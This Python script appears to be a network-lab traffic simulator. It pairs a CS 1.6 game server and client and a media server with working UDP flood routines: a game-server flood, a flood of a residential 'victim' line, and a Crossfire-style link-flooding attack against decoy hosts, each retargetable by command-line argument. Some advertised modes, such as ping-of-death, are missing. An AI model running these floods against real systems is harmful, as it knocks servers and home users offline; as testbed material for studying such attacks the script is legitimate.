#!/usr/bin/env python3
"""
PTCL 2010 Traffic Simulation Engine
Simulates authentic 2010 traffic profiles:
1. CS 1.6 / TF2 Game Client (UDP 27015, 64-tick, ~100-byte packets)
2. PTCL Buzz Media Portal (HTTP file stream)
3. Direct Rage DoS (UDP 27015 high-rate flood)
4. Targeted Player DoS (residential line flooding)
5. Indirect DDoS / Crossfire Attack (Link Flooding Attack on core transit link)
6. ICMP Ping of Death / Ping Flooding
"""

import socket
import time
import argparse
import threading
import sys
import os
import random

def run_game_server(bind_ip="0.0.0.0", port=27015):
    """Runs a 64-tick CS 1.6 / TF2 echo server with telemetry."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind((bind_ip, port))
    print(f"[GAME-SERVER] Listening on UDP {bind_ip}:{port} (CS 1.6 / TF2 64-Tick Server)")
    pkt_count = 0
    start_time = time.time()
    
    while True:
        try:
            data, addr = sock.recvfrom(2048)
            pkt_count += 1
            # Echo back timestamp for latency calculation
            sock.sendto(data, addr)
            if pkt_count % 300 == 0:
                elapsed = time.time() - start_time
                pps = pkt_count / elapsed if elapsed > 0 else 0
                print(f"[GAME-SERVER] Received {pkt_count} packets. Current rate: {pps:.1f} pkts/sec from {addr}")
        except Exception as e:
            print(f"[GAME-SERVER] Error: {e}")
            break

def run_game_client(server_ip="10.3.0.10", port=27015, tickrate=64, duration=60):
    """Simulates legitimate player playing CS 1.6 (64 pkts/sec, ~120 bytes)."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(1.0)
    interval = 1.0 / tickrate
    print(f"[GAME-CLIENT] Connecting to {server_ip}:{port} at {tickrate} ticks/sec (~2 Mbps ADSL)")
    
    sent = 0
    received = 0
    latencies = []
    end_time = time.time() + duration
    
    while time.time() < end_time:
        sent += 1
        t_sent = time.time()
        # Simulated player state packet (movement, pitch, yaw)
        payload = f"TICK:{sent}:{t_sent}".encode('ascii')
        padding = b'X' * (120 - len(payload)) # Match ~120 byte CS 1.6 usercmd
        sock.sendto(payload + padding, (server_ip, port))
        
        try:
            data, _ = sock.recvfrom(512)
            t_recv = time.time()
            received += 1
            parts = data.decode('ascii', errors='ignore').split(':')
            if len(parts) >= 3:
                rtt = (t_recv - float(parts[2])) * 1000.0
                latencies.append(rtt)
                if sent % 64 == 0: # Print every 1 sec
                    avg_lat = sum(latencies[-64:]) / len(latencies[-64:])
                    loss = ((sent - received) / sent) * 100.0
                    print(f"[GAME-CLIENT] Ping: {avg_lat:.1f} ms | Loss: {loss:.1f}% | Sent: {sent} | Recv: {received}")
        except socket.timeout:
            if sent % 30 == 0:
                print(f"[GAME-CLIENT] PACKET LOSS DETECTED (Ping Timeout) | Sent: {sent}")
        
        # Sleep to maintain tick rate
        time.sleep(interval)
        
    print("\n--- Game Client Session Summary ---")
    loss_rate = ((sent - received) / sent) * 100.0 if sent > 0 else 0
    avg_rtt = sum(latencies) / len(latencies) if latencies else 0
    print(f"Total Sent: {sent}, Received: {received}, Packet Loss: {loss_rate:.2f}%, Avg Ping: {avg_rtt:.2f} ms")

def run_movie_server(bind_ip="0.0.0.0", port=80):
    """Runs lightweight HTTP server providing movie download chunks."""
    from http.server import HTTPServer, BaseHTTPRequestHandler
    
    class MovieHandler(BaseHTTPRequestHandler):
        def do_GET(self):
            # Respond with simulated 20MB movie stream
            self.send_response(200)
            self.send_header('Content-Type', 'video/mp4')
            self.send_header('Content-Length', '20971520') # 20MB
            self.end_headers()
            chunk = b'M' * 65536 # 64KB chunks
            for _ in range(320): # 320 * 64KB = 20MB
                try:
                    self.wfile.write(chunk)
                except Exception:
                    break
        def log_message(self, format, *args):
            return # Quiet logging
            
    server = HTTPServer((bind_ip, port), MovieHandler)
    print(f"[PTCL-BUZZ-SERVER] Media server active on port {port} (Serving movie streams)")
    server.serve_forever()

def run_rage_dos(target_ip="10.3.0.10", port=27015, rate_kbps=3000, duration=30):
    """Simulates an angry player flooding the game server with high-rate UDP packets."""
    print(f"[RAGE-DOS] Launching UDP Flood against Game Server {target_ip}:{port} for {duration}s")
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = b'A2S_INFO_FLOOD_GARBAGE_' + (b'R' * 1200) # Oversized 1.2KB payload
    pkt_size_bits = len(payload) * 8
    pkt_interval = (pkt_size_bits) / (rate_kbps * 1000.0)
    
    end_time = time.time() + duration
    sent = 0
    while time.time() < end_time:
        sock.sendto(payload, (target_ip, port))
        sent += 1
        if sent % 500 == 0:
            print(f"[RAGE-DOS] Flooding... {sent} packets sent to {target_ip}:{port}")
        time.sleep(max(0.0001, pkt_interval))
    print(f"[RAGE-DOS] Flood complete. Sent {sent} packets.")

def run_targeted_player_dos(victim_ip="10.2.0.10", port=5001, duration=30):
    """Simulates targeting a victim player's 2 Mbps ADSL line to choke their modem."""
    print(f"[TARGETED-DOS] Saturating residential ADSL link of victim {victim_ip} for {duration}s")
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = b'SUBSCRIBER_CRASH_' + (b'X' * 1400) # Max MTU packets
    # Flood at 3 Mbps to completely overwhelm 2 Mbps ADSL queue
    end_time = time.time() + duration
    sent = 0
    while time.time() < end_time:
        sock.sendto(payload, (victim_ip, port))
        sent += 1
        time.sleep(0.0035) # ~3 Mbps
        if sent % 200 == 0:
            print(f"[TARGETED-DOS] Overwhelming victim line {victim_ip}... {sent} pkts sent")
    print(f"[TARGETED-DOS] Finished flooding victim.")

def run_crossfire_attack(target_link_decoys=["10.3.0.20", "10.3.0.30"], rate_per_bot_mbps=4.0, duration=30):
    """
    Indirect DDoS / Crossfire Attack (Link Flooding Attack):
    Targets transit link (s1 <-> s5) by flooding decoy servers with legitimate-looking HTTP/UDP traffic.
    The Game Server (10.3.0.10) receives ZERO malicious packets, but its transit link is 100% choked!
    """
    print(f"[CROSSFIRE-ATTACK] Starting Indirect Link Flooding Attack against DC Backbone Transit Link!")
    print(f"[CROSSFIRE-ATTACK] Flooding Decoy Endpoints: {target_link_decoys} (Game Server is untouched!)")
    
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = b'CROSSFIRE_FLOW_STREAM_' + (b'Z' * 1300)
    pkt_size_bits = len(payload) * 8
    interval = (pkt_size_bits) / (rate_per_bot_mbps * 1_000_000.0)
    
    end_time = time.time() + duration
    sent = 0
    while time.time() < end_time:
        decoy = random.choice(target_link_decoys)
        sock.sendto(payload, (decoy, 80)) # Port 80 looks like web traffic!
        sent += 1
        if sent % 300 == 0:
            print(f"[CROSSFIRE-ATTACK] Saturated transit link: {sent} pkts routed through backbone bottleneck")
        time.sleep(max(0.0002, interval))
    print(f"[CROSSFIRE-ATTACK] Attack finished. Choked link transit with {sent} bulk packets.")

if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='PTCL 2010 Traffic Simulator')
    parser.add_argument('--mode', required=True, choices=[
        'game-server', 'game-client', 'movie-server', 'movie-client',
        'rage-dos', 'targeted-dos', 'crossfire-attack'
    ], help='Traffic simulation role')
    parser.add_argument('--target-ip', default='10.3.0.10', help='Target IP address')
    parser.add_argument('--port', type=int, default=27015, help='Target port')
    parser.add_argument('--duration', type=int, default=45, help='Duration in seconds')
    args = parser.parse_args()

    if args.mode == 'game-server':
        run_game_server(port=args.port)
    elif args.mode == 'game-client':
        run_game_client(server_ip=args.target_ip, port=args.port, duration=args.duration)
    elif args.mode == 'movie-server':
        run_movie_server(port=args.port)
    elif args.mode == 'rage-dos':
        run_rage_dos(target_ip=args.target_ip, port=args.port, duration=args.duration)
    elif args.mode == 'targeted-dos':
        run_targeted_player_dos(victim_ip=args.target_ip, port=args.port, duration=args.duration)
    elif args.mode == 'crossfire-attack':
        run_crossfire_attack(duration=args.duration)
